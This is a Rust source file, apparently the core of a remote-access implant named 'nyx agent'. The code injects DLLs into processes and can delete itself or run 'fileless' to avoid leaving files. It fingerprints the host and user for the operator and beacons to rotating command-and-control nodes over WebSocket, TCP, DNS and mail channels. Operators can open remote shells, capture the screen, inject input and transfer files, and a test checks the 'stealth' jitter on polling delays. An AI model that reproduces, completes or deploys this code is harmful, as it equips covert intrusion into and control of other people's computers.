fn pinned_server_key(args: &AgentArgs) -> Result<[u8; nyx_noise::KEY_LEN], String> {
    let text = args
        .server_pubkey
        .clone()
        .or_else(|| std::env::var("NYX_SERVER_PUBKEY").ok())
        .or_else(|| option_env!("NYX_SERVER_PUBKEY").map(str::to_string));
    let Some(text) = text else {
        return Err(
            "sunucu public key gerekli: --server-pubkey <hex>, NYX_SERVER_PUBKEY ya da build sirasinda NYX_SERVER_PUBKEY"
                .to_string(),
        );
    };
    nyx_noise::unhex(&text).map_err(|error| error.to_string())
}

pub async fn run(args: AgentArgs) {
    crate::logging::init(args.debug || std::env::var("NYX_DEBUG").ok().as_deref() == Some("1"));
    if let Some(pid) = args.inject_self_pid {
        let dll = args.inject_dll.clone().unwrap_or_else(|| {
            std::env::current_exe()
                .ok()
                .and_then(|path| path.parent().map(|dir| dir.join("nyx_agent_dll.dll")))
                .map(|path| path.display().to_string())
                .unwrap_or_else(|| "nyx_agent_dll.dll".to_string())
        });
        match crate::inject::run(pid, "self", &dll) {
            Ok(message) => {
                println!("{message}");
                std::process::exit(0);
            }
            Err(error) => {
                eprintln!("inject-self: {error}");
                std::process::exit(1);
            }
        }
    }
    if let Some(pid) = args.inject_pid {
        let dll = args
            .inject_dll
            .clone()
            .unwrap_or_else(|| "C:\\Windows\\System32\\version.dll".to_string());
        match crate::inject::run(pid, &args.inject_technique, &dll) {
            Ok(message) => {
                println!("{message}");
                std::process::exit(0);
            }
            Err(error) => {
                eprintln!("inject: {error}");
                std::process::exit(1);
            }
        }
    }
    if args.self_delete {
        selfdestruct::arm();
    }
    let mut token = args
        .token
        .clone()
        .or_else(|| std::env::var("NYX_TOKEN").ok())
        .filter(|value| !value.is_empty());
    let auto_enroll = args.auto_enroll
        || std::env::var("NYX_AUTO_ENROLL").ok().as_deref() == Some("1");
    let mut auto_token: Option<String> = None;
    if token.is_none() && auto_enroll {
        let host = machine::hostname();
        let machine_id = machine::machine_id();
        let mac = machine::mac_address();
        let derived = nyx_protocol::auto_enroll::token(&machine_id, &host, &mac);
        tracing::info!(host = %host, mac = %mac, "auto-enroll token derived from hardware fingerprint");
        auto_token = Some(derived.clone());
        token = Some(derived);
    }
    if token.is_none() && args.gateway.is_none() {
        eprintln!(
            "usage: nyx agent --gateway <host:port> --enroll <token> --server-pubkey <hex> [--id name] [--tags a,b]"
        );
        std::process::exit(1);
    }
    let token = token.unwrap_or_default();

    let fileless = std::env::var("NYX_FILELESS").ok().as_deref() == Some("1");
    if fileless {
        tracing::info!("fileless run: no state or key file is written to disk");
    } else {
        let binary = std::env::current_exe()
            .map(|path| path.display().to_string())
            .unwrap_or_else(|_| "?".to_string());
        tracing::info!(
            state = %args.state.display(),
            key = %args.key.display(),
            binary = %binary,
            self_delete = args.self_delete,
            "on-disk footprint for this agent"
        );
    }
    let memory_keys: Mutex<Option<nyx_noise::StaticKeys>> = Mutex::new(None);
    let saved = if fileless {
        session::AgentState::default()
    } else {
        session::load(&args.state)
    };
    let mut agent_id = args
        .id
        .clone()
        .or_else(|| saved.id.clone())
        .unwrap_or_else(|| {
            if args.auto_enroll || std::env::var("NYX_AUTO_ENROLL").ok().as_deref() == Some("1") {
                machine::hostname()
            } else {
                "agent".to_string()
            }
        });
    let host = machine::hostname();
    let machineid = machine::machine_id();
    let user = std::env::var("USERNAME")
        .or_else(|_| std::env::var("USER"))
        .unwrap_or_else(|_| "user".to_string());
    let mac = machine::mac_address();
    let mut hello = json!({
        "type": msg::HELLO,
        "token": token,
        "host": host,
        "machineid": machineid,
        "mac": mac,
        "user": user,
        "os": std::env::consts::OS,
        "tags": args.tags.clone(),
    });
    if args.id.is_some() || saved.id.is_some() {
        hello["id"] = json!(agent_id);
    }
    if let Some(saved_session) = &saved.session {
        if agent_id != "agent" {
            hello["session"] = json!(saved_session);
        }
    }
    if let Some(saved_token) = &saved.token {
        hello["token"] = json!(saved_token);
    }
    if let Some(mailbox) = &args.mail_address {
        hello["mailbox"] = json!(mailbox);
    }

    let noise_identity = if args.gateway.is_some() {
        let pinned = match pinned_server_key(&args) {
            Ok(pinned) => pinned,
            Err(error) => {
                eprintln!("{error}");
                std::process::exit(1);
            }
        };
        let keys = if fileless {
            let cached = { memory_keys.lock().expect("keys").as_ref().cloned() };
            match cached {
                Some(keys) => keys,
                None => match nyx_noise::StaticKeys::generate() {
                    Ok(keys) => {
                        *memory_keys.lock().expect("keys") = Some(keys.clone());
                        keys
                    }
                    Err(error) => {
                        eprintln!("agent key: {error}");
                        std::process::exit(1);
                    }
                },
            }
        } else {
            match nyx_noise::FileKeyStore::new(&args.key).load_or_create() {
                Ok(keys) => keys,
                Err(error) => {
                    eprintln!("agent key: {error}");
                    std::process::exit(1);
                }
            }
        };
        tracing::debug!(public = %keys.public_hex(), "static identity loaded");
        Some(NoiseIdentity {
            keys,
            pinned,
            campaign: args.campaign.clone(),
        })
    } else {
        None
    };

    let mut beacons: Vec<beacon::Settings> = Vec::new();
    let mut node_plans: Vec<NodePlan> = Vec::new();
    let mesh_credential: Mutex<Option<Value>> = Mutex::new(None);
    let mut current_node = String::new();
    let mut initial_nyx: Option<bool> = None;
    let mut resolved = match args.gateway.clone() {
        Some(gateway) => {
            let identity = noise_identity.as_ref().expect("checked above");
            let enroll = args.enroll.clone().or_else(|| auto_token.clone());
            let reply = provision_loop(&gateway, &hello, enroll.as_deref(), identity).await;
            if let Some(id) = reply
                .get("agent")
                .or_else(|| reply.get("id"))
                .and_then(Value::as_str)
                .filter(|value| !value.is_empty())
            {
                agent_id = id.to_string();
                hello["id"] = json!(agent_id);
            }
            if let Some(token) = reply.get("session").and_then(Value::as_str) {
                hello["session"] = json!(token);
            }
            if let Some(token) = reply.get("token").and_then(Value::as_str) {
                hello["token"] = json!(token);
                tracing::debug!(agent = %agent_id, "agent token issued");
            }
            if !fileless {
                session::save(
                    &args.state,
                    &session::AgentState {
                        id: Some(agent_id.clone()),
                        session: hello
                            .get("session")
                            .and_then(Value::as_str)
                            .map(str::to_string),
                        token: hello
                            .get("token")
                            .and_then(Value::as_str)
                            .map(str::to_string),
                    },
                );
            }
            let config = reply
                .get("config")
                .cloned()
                .unwrap_or_else(|| reply.clone());
            if let Some(settings) = beacon_settings(&config) {
                beacons.push(settings);
            }
            current_node = config
                .get("node")
                .and_then(Value::as_str)
                .unwrap_or_default()
                .to_string();
            let primary_pin = noise_identity
                .as_ref()
                .map(|identity| identity.pinned)
                .unwrap_or([0u8; nyx_noise::KEY_LEN]);
            if let (Some(url), Some(token)) = (
                config.get("httpUrl").and_then(Value::as_str),
                hello.get("token").and_then(Value::as_str),
            ) {
                node_plans.push(NodePlan {
                    node: current_node.clone(),
                    gateway: args.gateway.clone().unwrap_or_default(),
                    pin: primary_pin,
                    http_url: url.to_string(),
                    token: token.to_string(),
                    session: hello
                        .get("session")
                        .and_then(Value::as_str)
                        .map(str::to_string),
                    config: config.clone(),
                });
            }
            let credential = config.get("meshCredential").cloned();
            if let Some(credential) = &credential {
                if let Ok(mut slot) = mesh_credential.lock() {
                    *slot = Some(credential.clone());
                }
            }
            let nodes = config
                .get("meshNodes")
                .and_then(Value::as_array)
                .cloned()
                .unwrap_or_default();
            for node in &nodes {
                let Some(gateway) = node.get("gateway").and_then(Value::as_str) else {
                    continue;
                };
                if node.get("node").and_then(Value::as_str) == Some(current_node.as_str()) {
                    continue;
                }
                let Some(pin) = node
                    .get("pubkey")
                    .and_then(Value::as_str)
                    .and_then(|value| nyx_noise::unhex(value).ok())
                else {
                    continue;
                };
                let Some(credential) = credential.as_ref() else {
                    continue;
                };
                match try_provision(
                    gateway,
                    &hello,
                    None,
                    Some(credential),
                    &identity.keys,
                    &pin,
                    &identity.campaign,
                )
                .await
                {
                    Ok(other) => {
                        if let Some(config) = other.get("config") {
                            if let Some(settings) = beacon_settings(config) {
                                beacons.push(settings);
                            }
                            if let Some(url) = config.get("httpUrl").and_then(Value::as_str) {
                                let token = other
                                    .get("token")
                                    .and_then(Value::as_str)
                                    .map(str::to_string)
                                    .unwrap_or_default();
                                node_plans.push(NodePlan {
                                    node: node
                                        .get("node")
                                        .and_then(Value::as_str)
                                        .unwrap_or_default()
                                        .to_string(),
                                    gateway: gateway.to_string(),
                                    pin,
                                    http_url: url.to_string(),
                                    token,
                                    session: other
                                        .get("session")
                                        .and_then(Value::as_str)
                                        .map(str::to_string),
                                    config: config.clone(),
                                });
                            }
                        }
                        tracing::debug!(node = %gateway, "mesh node provisioned");
                    }
                    Err(error) => {
                        tracing::debug!(node = %gateway, error = %error, "mesh node unreachable");
                    }
                }
            }
            initial_nyx = nyx_from_config(&config);
            match resolved_from_config(&config, &mut hello) {
                Ok(resolved) => resolved,
                Err(error) => {
                    tracing::error!(error = %error, "provision config rejected");
                    std::process::exit(1);
                }
            }
        }
        None => match resolved_from_args(&args) {
            Ok(resolved) => resolved,
            Err(error) => {
                eprintln!("{error}");
                std::process::exit(1);
            }
        },
    };

    let (events, mut events_rx) = mpsc::unbounded_channel::<Event>();
    let out: Arc<Mutex<Option<mpsc::UnboundedSender<Value>>>> = Arc::new(Mutex::new(None));
    let send: SendFn = {
        let out = out.clone();
        Arc::new(move |payload: String| {
            let out = out.clone();
            Box::pin(async move {
                let value: Value = serde_json::from_str(&payload).unwrap_or(Value::Null);
                let sender = out.lock().expect("out mutex").clone();
                match sender {
                    Some(tx) => tx.send(value).map_err(|_| "closed".to_string()),
                    None => Err("no-transport".to_string()),
                }
            })
        })
    };
    let outbox = Outbox::spawn(send, Duration::from_secs(2));

    {
        let outbox = outbox.clone();
        tokio::spawn(async move {
            let mut ticker = tokio::time::interval(Duration::from_secs(2));
            loop {
                ticker.tick().await;
                for (level, message) in crate::logging::drain() {
                    let frame = json!({
                        "type": nyx_protocol::msg::LOG,
                        "level": level,
                        "message": message,
                    });
                    outbox.enqueue(frame.to_string());
                }
            }
        });
    }

    let transport_dns = resolved.transport.eq_ignore_ascii_case("dns");
    let transport_mail = resolved.transport.to_ascii_lowercase().starts_with("mail");
    let _ = (transport_dns, transport_mail);
    let rt = Arc::new(Runtime {
        token: hello
            .get("token")
            .and_then(Value::as_str)
            .unwrap_or_default()
            .to_string(),
        agent_id,
        hello: Mutex::new(hello),
        events,
        out,
        connected: Arc::new(AtomicBool::new(false)),
        ws_pending: Arc::new(AtomicBool::new(false)),
        poll_cancel: Arc::new(AtomicBool::new(false)),
        epoch: Arc::new(AtomicU64::new(0)),
        batch: tokio::sync::Mutex::new(BatchShell::new()),
        pty: tokio::sync::Mutex::new(None),
        pty_in: Mutex::new(Vec::new()),
        screen: tokio::sync::Mutex::new(None),
        outbox,
        download_cap: Arc::new(AtomicUsize::new(download_cap(&resolved.transport))),
        seen_messages: Mutex::new(HashSet::new()),
        state_path: args.state.clone(),
        key_path: args.key.clone(),
        self_delete: args.self_delete,
        beacons: Mutex::new(beacons.clone()),
        node_plans: Mutex::new(node_plans.clone()),
        current_node: Mutex::new(current_node.clone()),
        mesh_credential: Mutex::new(mesh_credential.lock().expect("credential").clone()),
        nyx: Arc::new(AtomicBool::new(initial_nyx.unwrap_or_else(nyx_enabled))),
    });

    tracing::debug!(
        plans = node_plans.len(),
        beacons = beacons.len(),
        node = %current_node,
        "mesh plans ready"
    );
    let identity_arc = noise_identity
        .as_ref()
        .map(|identity| std::sync::Arc::new(identity.clone()));
    let mut epoch = 0u64;
    let mut handles: Vec<JoinHandle<()>> = Vec::new();
    start_transport(&rt, &resolved, epoch, &mut handles, identity_arc.as_ref());
    if !beacons.is_empty() {
        tokio::spawn(beacon::run(rt.clone()));
    }
    if node_plans.len() > 1 {
        if let Some(identity) = identity_arc.clone() {
            tokio::spawn(rotation::run(rt.clone(), identity));
        }
    }

    if args.gateway.is_some() {
        let rt = rt.clone();
        let enroll = args.enroll.clone();
        let identity = identity_arc.clone();
        tokio::spawn(async move {
            let Some(identity) = identity else { return };
            loop {
                tokio::time::sleep(Duration::from_secs(300)).await;
                let hello = hello_value(&rt);
                if hello.get("session").is_none() {
                    continue;
                }
                let current = rt
                    .current_node
                    .lock()
                    .map(|node| node.clone())
                    .unwrap_or_default();
                let plan = rt
                    .node_plans
                    .lock()
                    .ok()
                    .and_then(|plans| plans.iter().find(|plan| plan.node == current).cloned());
                let Some(plan) = plan else { continue };
                let credential = rt
                    .mesh_credential
                    .lock()
                    .ok()
                    .and_then(|value| value.clone());
                match try_provision(
                    &plan.gateway,
                    &hello,
                    None,
                    credential.as_ref(),
                    &identity.keys,
                    &plan.pin,
                    &identity.campaign,
                )
                .await
                {
                    Ok(reply) => {
                        let mut updated = hello_value(&rt);
                        if let Some(token) = reply.get("session") {
                            updated["session"] = token.clone();
                        }
                        if let Some(token) = reply.get("token") {
                            updated["token"] = token.clone();
                        }
                        set_hello(&rt, updated);
                        if let Ok(mut plans) = rt.node_plans.lock() {
                            if let Some(entry) =
                                plans.iter_mut().find(|entry| entry.node == plan.node)
                            {
                                if let Some(token) = reply.get("token").and_then(Value::as_str) {
                                    entry.token = token.to_string();
                                }
                                if let Some(session) = reply.get("session").and_then(Value::as_str)
                                {
                                    entry.session = Some(session.to_string());
                                }
                            }
                        }
                    }
                    Err(error) => {
                        tracing::debug!(error = %error, "session refresh failed");
                        let Some(enroll) = enroll.as_deref() else {
                            continue;
                        };
                        let mut retry = hello_value(&rt);
                        if let Some(object) = retry.as_object_mut() {
                            object.remove("session");
                        }
                        let _ = try_provision(
                            &plan.gateway,
                            &retry,
                            Some(enroll),
                            None,
                            &identity.keys,
                            &plan.pin,
                            &identity.campaign,
                        )
                        .await;
                    }
                }
            }
        });
    }

    let mut failures: u32 = 0;
    let mut poll_handle: Option<JoinHandle<()>> = None;
    let mut stdin_open = true;
    let mut lines = tokio::io::BufReader::new(tokio::io::stdin()).lines();

    loop {
        tokio::select! {
            _ = tokio::signal::ctrl_c() => {
                pty_close(&rt).await;
                rt.cleanup_on_exit_if_requested();
                std::process::exit(0);
            }
            line = lines.next_line(), if stdin_open => {
                match line {
                    Ok(Some(text)) => {
                        if matches!(text.trim(), "exit" | "quit") {
                            pty_close(&rt).await;
                            rt.cleanup_on_exit_if_requested();
                            std::process::exit(0);
                        }
                    }
                    _ => stdin_open = false,
                }
            }
            maybe_event = events_rx.recv() => {
                let Some(event) = maybe_event else { break };
                match event {
                    Event::Up => {
                        failures = 0;
                        rt.poll_cancel.store(true, Ordering::SeqCst);
                        if let Some(handle) = poll_handle.take() {
                            handle.abort();
                        }
                    }
                    Event::Down => {
                        if rt.epoch.load(Ordering::SeqCst) != epoch {
                            continue;
                        }
                        failures += 1;
                        if failures >= 3 && poll_handle.is_none() {
                            poll_handle = Some(start_poll(rt.clone(), resolved.http_url.clone()));
                        }
                        let delay = if poll_handle.is_some() {
                            Duration::from_secs(30)
                        } else {
                            Duration::from_secs(5)
                        };
                        let retry = rt.clone();
                        let retry_url = resolved.ws_url.clone();
                        let retry_epoch = epoch;
                        tokio::spawn(async move {
                            tokio::time::sleep(delay).await;
                            if retry.epoch.load(Ordering::SeqCst) == retry_epoch
                                && !retry.connected.load(Ordering::SeqCst)
                            {
                                spawn_ws(retry.clone(), retry_url, retry_epoch);
                            }
                        });
                    }
                    Event::Task { id, cmd } => {
                        tokio::spawn(handle_task(rt.clone(), id, cmd));
                    }
                    Event::PtyIn(_) => {
                        let chunks = std::mem::take(&mut *rt.pty_in.lock().expect("pty in"));
                        if !chunks.is_empty() {
                            let mut joined = Vec::with_capacity(chunks.iter().map(Vec::len).sum());
                            for chunk in chunks {
                                joined.extend_from_slice(&chunk);
                            }
                            pty_write(&rt, &joined).await;
                        }
                    }
                    Event::Resize { cols, rows } => pty_resize(&rt, cols, rows).await,
                    Event::PtyClose => pty_close(&rt).await,
                    Event::PtyOpen => pty_resize(&rt, 120, 30).await,
                    Event::Control(value) => {
                        tokio::spawn(download::handle(rt.clone(), value));
                    }
                    Event::Message(value) => {
                        tokio::spawn(handle_message(rt.clone(), value));
                    }
                    Event::ScreenStart { monitor, encoder } => {
                        tokio::spawn({
                            let rt = rt.clone();
                            async move { screen::start(&rt, monitor, encoder).await }
                        });
                    }
                    Event::ScreenMonitors { request, encoder } => {
                        tokio::spawn({
                            let rt = rt.clone();
                            async move {
                                let monitors = screen::probe_monitors(encoder.as_deref()).await;
                                if let Some(tx) = rt.out.lock().expect("out mutex").clone() {
                                    let _ = tx.send(json!({
                                        "type": msg::SCREEN_MONITORS,
                                        "request": request,
                                        "monitors": monitors,
                                    }));
                                }
                            }
                        });
                    }
                    Event::ScreenStop => {
                        tokio::spawn({
                            let rt = rt.clone();
                            async move { screen::stop(&rt).await }
                        });
                    }
                    Event::ScreenInput(value) => screen::inject(&value),
                    Event::Reconfigure(value) => {
                        let config = value.get("config").cloned().unwrap_or(value.clone());
                        let mut updated_hello = hello_value(&rt);
                        match resolved_from_config(&config, &mut updated_hello) {
                            Ok(next) => {
                                let protocol_nyx = nyx_from_config(&config)
                                    .unwrap_or_else(|| rt.nyx.load(Ordering::SeqCst));
                                rt.nyx.store(protocol_nyx, Ordering::SeqCst);
                                for handle in handles.drain(..) {
                                    handle.abort();
                                }
                                if let Some(handle) = poll_handle.take() {
                                    handle.abort();
                                }
                                *rt.out.lock().expect("out mutex") = None;
                                rt.connected.store(false, Ordering::SeqCst);
                                rt.ws_pending.store(false, Ordering::SeqCst);
                                rt.poll_cancel.store(true, Ordering::SeqCst);
                                failures = 0;
                                epoch = rt.epoch.fetch_add(1, Ordering::SeqCst) + 1;
                                set_hello(&rt, updated_hello);
                                rt.download_cap
                                    .store(download_cap(&next.transport), Ordering::SeqCst);
                                if !transport_supports_pty(&next.transport) {
                                    if let Some(mut shell) = rt.pty.lock().await.take() {
                                        shell.kill();
                                        tracing::info!(
                                            transport = %next.transport,
                                            "PTY session closed (transport cannot carry it)"
                                        );
                                    }
                                }
                                                    tracing::info!(transport = %next.transport, "transport switched");
                                resolved = next;
                                start_transport(&rt, &resolved, epoch, &mut handles, identity_arc.as_ref());
                            }
                            Err(error) => {
                                tracing::error!(error = %error, "reconfigure rejected");
                            }
                        }
                    }
                }
            }
        }
    }
}

fn transport_supports_pty(transport: &str) -> bool {
    transport.eq_ignore_ascii_case("ws") || transport.eq_ignore_ascii_case("tcp")
}

fn download_cap(transport: &str) -> usize {
    if transport.eq_ignore_ascii_case("dns") {
        1000
    } else if transport.to_ascii_lowercase().starts_with("mail") {
        16 * 1024
    } else {
        usize::MAX
    }
}

fn start_transport(
    rt: &Arc<Runtime>,
    resolved: &Resolved,
    epoch: u64,
    handles: &mut Vec<JoinHandle<()>>,
    identity: Option<&std::sync::Arc<NoiseIdentity>>,
) {
    if resolved.transport.eq_ignore_ascii_case("tcp") {
        let Some(server) = resolved.tcp_server.clone() else {
            tracing::error!("tcp transport has no server address");
            return;
        };
        let Some(identity) = identity.cloned() else {
            tracing::error!("tcp transport needs the noise identity (--server-pubkey)");
            return;
        };
        handles.push(tcp_client::spawn(rt.clone(), server, identity, epoch));
    } else if resolved.transport.eq_ignore_ascii_case("dns") {
        let server = resolved.dns_server.clone().expect("resolved");
        handles.push(tokio::spawn(dns_client::run(
            rt.clone(),
            server,
            std::sync::Arc::new(dns_client::Options {
                label: resolved.dns_label.clone(),
                key: resolved.dns_key,
                suffix: resolved.dns_suffix.clone(),
            }),
        )));
    } else if resolved.transport.to_ascii_lowercase().starts_with("mail") {
        let (config, address, server_address) = resolved.mail.clone().expect("resolved");
        handles.push(tokio::spawn(mail_client::run(
            rt.clone(),
            config,
            address,
            server_address,
        )));
    } else if resolved.force_poll {
        handles.push(start_poll(rt.clone(), resolved.http_url.clone()));
    } else {
        handles.push(spawn_ws(rt.clone(), resolved.ws_url.clone(), epoch));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn poll_needs_only_an_http_endpoint() {
        let mut hello = json!({});
        let config = json!({
            "transport": "poll",
            "httpUrl": "http://127.0.0.1:8080",
        });
        let resolved = resolved_from_config(&config, &mut hello).expect("poll config");
        assert_eq!(resolved.transport, "poll");
        assert!(resolved.force_poll);
    }
}

#[cfg(test)]
mod poll_tests {
    use super::*;

    #[test]
    fn poll_delay_clamps_and_defaults() {
        assert_eq!(poll_delay(None, false, 200, 3_600_000), Duration::ZERO);
        assert_eq!(
            poll_delay(Some(0), false, 200, 3_600_000),
            Duration::from_millis(200)
        );
        assert_eq!(
            poll_delay(Some(u64::MAX), false, 200, 3_600_000),
            Duration::from_millis(3_600_000)
        );
        assert_eq!(
            poll_delay(Some(5_000), false, 200, 3_600_000),
            Duration::from_millis(5_000)
        );
    }

    #[test]
    fn stealth_delay_expands_between_one_and_four_times() {
        for _ in 0..200 {
            let delay = poll_delay(Some(5_000), true, 200, 3_600_000).as_millis() as u64;
            assert!((5_000..20_000).contains(&delay), "delay={delay}");
        }
    }
}
